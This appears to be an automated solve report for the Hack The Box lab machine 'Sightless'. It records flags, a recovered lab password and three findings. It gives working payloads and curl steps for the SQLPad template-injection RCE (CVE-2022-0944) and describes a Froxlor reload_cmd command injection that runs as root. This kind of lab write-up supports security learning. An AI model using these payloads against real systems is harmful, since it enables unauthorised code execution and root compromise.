# Sightless (HTB machine 624)

- **Difficulty** 38 (Easy), Linux
- **Started** 2026-11-27T00:09:41Z, IP `10.129.231.103`
- **ArTeX task** 80
- **User flag** `44608e7fee6e3f011776b10bd7ad5ec0` — accepted
- **Root flag** `192ffe85f522c04cf01c2547e0a867b9` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 227 blobs referencing `10.129.231.103`.
- ArTeX task `80`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — CVE-2022-0944 SQLPad template injection RCE (unauthenticated due to SQLPAD_AUTH_DISABLED) (finding #152, `ssti_rce`)
  - **high** — Froxlor admin PHP-FPM reload command injection executed as root by Froxlor cron (finding #153, `os_command_injection`)
  - **critical** — Unauthenticated RCE (CVE-2022-0944) in SQLPad 6.10.0 via lodash template injection on POST /api/test-connection; commands execute as root inside the sqlpad … (finding #154, `rce`)

## Evidence-backed expansion

### Enumeration

- Asset: sqlpad.sightless.htb → 10.129.231.103:80 (nginx/1.18.0 front, SQLPad app) (finding #152)
- Product/version: SQLPad 6.10.0 (GET /api/app → "version":"6.10.0") (finding #152)
- Endpoint: POST /api/test-connection (finding #152)
- Parameters: any string field of the connection object: driver, data.* (e.g. data.host, data.database), host, database, filename, name (finding #152)
- Preconditions: SQLPAD_AUTH_DISABLED=true (noauth user = role:"admin"); without it, any user with the admin role suffices (finding #152)
- Container: c184118df0a6, IP 172.17.0.2, runs as root, no docker.sock (finding #152)
- Host: HTB Sightless 10.129.231.103 (Ubuntu; Apache 2.4.52 on the panel vhost). (finding #153)
- Interface: Froxlor panel admin.sightless.htb on 127.0.0.1:8080 (loopback only; reached via an SSH foothold / tunnel). (finding #153)
- Parameter: reload_cmd on POST /admin_phpsettings.php?page=fpmdaemons&id=1 (field of the "fpmdaemons" edit form, default value service php8.1-fpm restart). (finding #153)
- Trigger: POST /admin_settings.php?page=overview&part=phpfpm with phpfpm_enabled=0 then =1, and/or the periodic Froxlor master cron (which re-applies/reloads FPM as root). (finding #153)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #152 (critical, `ssti_rce`) — CVE-2022-0944 SQLPad template injection RCE (unauthenticated due to SQLPAD_AUTH_DISABLED)**
- **Attack path:** sqlpad.sightless.htb (10.129.231.103:80) runs SQLPad 6.10.0 with SQLPAD_AUTH_DISABLED=true, so the automatic noauth user holds the admin role. SQLPad renders every string field of a connection configuration through lodash _.template() before handing it to the database driver (lib/render-connection.js), and POST /api/test-connection is only guarded by mustBeAdmin. A {{ ... }} expression in data.host / data.database / filename therefore executes arbitrary JavaScript server-side, and the command's stdout is reflected verbatim back to the client inside the getaddrinfo ENOTFOUND <stdout> error. Result: unauthenticated remote command execution as uid=0 (root) inside the SQLPad Docker container.
- **Reproduction / commands:** (1) `bash # 0. No DNS for HTB vhosts — resolve locally, bypass proxy H='--resolve sqlpad.sightless.htb:80:10.129.231.103' # 1. Confirm SQLPad version and that the unauthenticated user is an admin curl -s --noproxy '*' $H http://sqlpad.sightless.htb/api/app # -> …

**Finding #153 (high, `os_command_injection`) — Froxlor admin PHP-FPM reload command injection executed as root by Froxlor cron**
- **Attack path:** On HTB Sightless (10.129.231.103) the Froxlor control panel is exposed on 127.0.0.1:8080 (vhost admin.sightless.htb). An authenticated Froxlor admin can replace the PHP-FPM daemon's free-text reload_cmd value (service php8.1-fpm restart) with an arbitrary shell command. Froxlor stores the value verbatim and later invokes it under its root-owned cron, so the attacker-controlled string is executed as uid=0(root) on the host. This was used to copy /root/root.txt out of the root-only home directory.
- **Reproduction / commands:** (1) Obtain a foothold as michael (from the SQLPad container chain; michael's password is insaneclownposse). Froxlor listens on 127.0.0.1:8080. (2) Fetch the login page and its CSRF token: <redacted> -s -c /tmp/cj1 -H 'Host: admin.sightless.htb' 'http://127.0.0.1:8080/' -o /tmp/l.html TOK=$(grep -oE 'name="csrf-token" content="[a-f0-9]+"' /tmp/l.html | grep -oE '[a-f0-9]{20,}') (3) Log in with the panel credentials recovered from michael's Chrome remote-debugging session (admin:<redacted>): Expected: POST 302, PHPSESSID cookie; an authenticated page returns <title>Froxlor with Dashboard/logout. (4) Read the FPM daemon form (fields + CSRF): curl -s -b /tmp/cj1 -H 'Host: admin.sightless.htb' 'http://127.0.0.1:8080/admin_phpsettings.php?page=fpmdaemons&action=edit&id=1' -o /tmp/f.html Confirm name="reload_cmd" value="service php8.1-fpm restart" and grab csrf_token.

**Finding #154 (critical, `rce`) — Unauthenticated RCE (CVE-2022-0944) in SQLPad 6.10.0 via lodash template injection on POST /api/test-connection; commands execute as root inside the sqlpad container.**
- **Attack path:** POST /api/test-connection on sqlpad.sightless.htb (10.129.231.103) compiles every string field of the attacker-supplied connection object with lodash's _.template(). Because SQLPad runs with SQLPAD_AUTH_DISABLED=true and SQLPAD_AUTH_DISABLED_DEFAULT_ROLE=admin, the mustBeAdmin guard is satisfied by the synthetic noauth admin user, so an unauthenticated request evaluates arbitrary JavaScript (process.mainModule.require('child_process')) and executes shell commands as root (uid=0) inside the SQLPad container (c184118df0a6, 172.17.0.2).
- **Reproduction / commands:** (1) Resolve the vhost (no DNS in the test container): --resolve sqlpad.sightless.htb:80:10.129.231.103, or add it to /etc/hosts. Bypass proxies with --noproxy '*'. (2) Confirm unauthenticated admin: curl -sS --noproxy '*' --resolve sqlpad.sightless.htb:80:10.129.231.103 http://sqlpad.sightless.htb/api/app → currentUser.id="noauth", currentUser.role="admin", version="6.10.0". (3) Confirm the route exists: a benign POST /api/test-connection returns 400 {"title":"SQLITE_CANTOPEN: unable to open database file"} (the advisory's /api/template returns 404 {"title":"Not found"} on 6.10.0). (4) Timing oracle: printf '{"driver":"sqlite","filename":"{{process.mainModule.require(\x27child_process\x27).execSync(\"sleep 5\").toString()}}","name":"t"}' > p_sleep.json curl -sS --noproxy '*' --resolve sqlpad.sightless.htb:80:10.129.231.103 \ → code=200 time=5.224218 …

### Privilege escalation

- **Finding #152 (critical) — CVE-2022-0944 SQLPad template injection RCE (unauthenticated due to SQLPAD_AUTH_DISABLED):** sqlpad.sightless.htb (10.129.231.103:80) runs SQLPad 6.10.0 with SQLPAD_AUTH_DISABLED=true, so the automatic noauth user holds the admin role. SQLPad renders every string field of a connection configuration through lodash _.template() before handing it to the database driver (lib/render-connection.js), and POST /api/test-connection is only guarded by mustBeAdmin. A {{ ... }} expression in data.host / data.database / filename therefore executes arbitrary JavaScript …
- **Finding #153 (high) — Froxlor admin PHP-FPM reload command injection executed as root by Froxlor cron:** On HTB Sightless (10.129.231.103) the Froxlor control panel is exposed on 127.0.0.1:8080 (vhost admin.sightless.htb). An authenticated Froxlor admin can replace the PHP-FPM daemon's free-text reload_cmd value (service php8.1-fpm restart) with an arbitrary shell command. Froxlor stores the value verbatim and later invokes it under its root-owned cron, so the attacker-controlled string is executed as uid=0(root) on the host. This was used to copy /root/root.txt out of the …
- **Finding #154 (critical) — Unauthenticated RCE (CVE-2022-0944) in SQLPad 6.10.0 via lodash template injection on POST /api/test-connection; commands execute as root inside the …:** POST /api/test-connection on sqlpad.sightless.htb (10.129.231.103) compiles every string field of the attacker-supplied connection object with lodash's _.template(). Because SQLPad runs with SQLPAD_AUTH_DISABLED=true and SQLPAD_AUTH_DISABLED_DEFAULT_ROLE=admin, the mustBeAdmin guard is satisfied by the synthetic noauth admin user, so an unauthenticated request evaluates arbitrary JavaScript (process.mainModule.require('child_process')) and executes shell commands as root …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 624).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=80` has status `done`, completed `2026-11-27T00:30:20.015973+00:00`.
- Findings recorded for this task: 3 (finding IDs #152, #153, #154).
- Measured impact recorded in finding reports: #152: 8 of 8 template payloads submitted during testing were evaluated server-side; 0 were filtered, escaped or rejected. Payload carriers that worked: data.host, data.database, top-level host, and filename (sqlite driver). Root in container confirmed by observation: uid=0(root) … | #153: 1 of 1 final reload_cmd payloads was executed as uid=0(root) gid=0(root) groups=0(root); the root-owned marker /tmp/hi.out contains that id output, plus a successful listing of /root (mode drwx------ 7 root root), proving root context. 1 root-only file was exfiltrated …

### Source references

- Queue entry: `notes/queue.json` (id 624, slug `sightless-624`, state `solved`, retired `true`).
- Task record: `data/tasks/80/` (68 files; task name `HTB Sightless (10.129.231.103)`).
- Local ARTEX task DB findings: #152, #153, #154.
- Captured transcripts: `data/transcripts/conv-153.jsonl`, `data/transcripts/conv-154.jsonl`, `data/transcripts/conv-155.jsonl`, `data/transcripts/exp80-planner.jsonl`, `data/transcripts/exp80-worker-i1034.jsonl`, `data/transcripts/exp80-worker-i1038.jsonl`, `data/transcripts/exp80-worker-i1039.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 227 blobs referencing `10.129.231.103`.
- Historical ARTEX run log: `.work/logs/box-624.log` (main checkout).
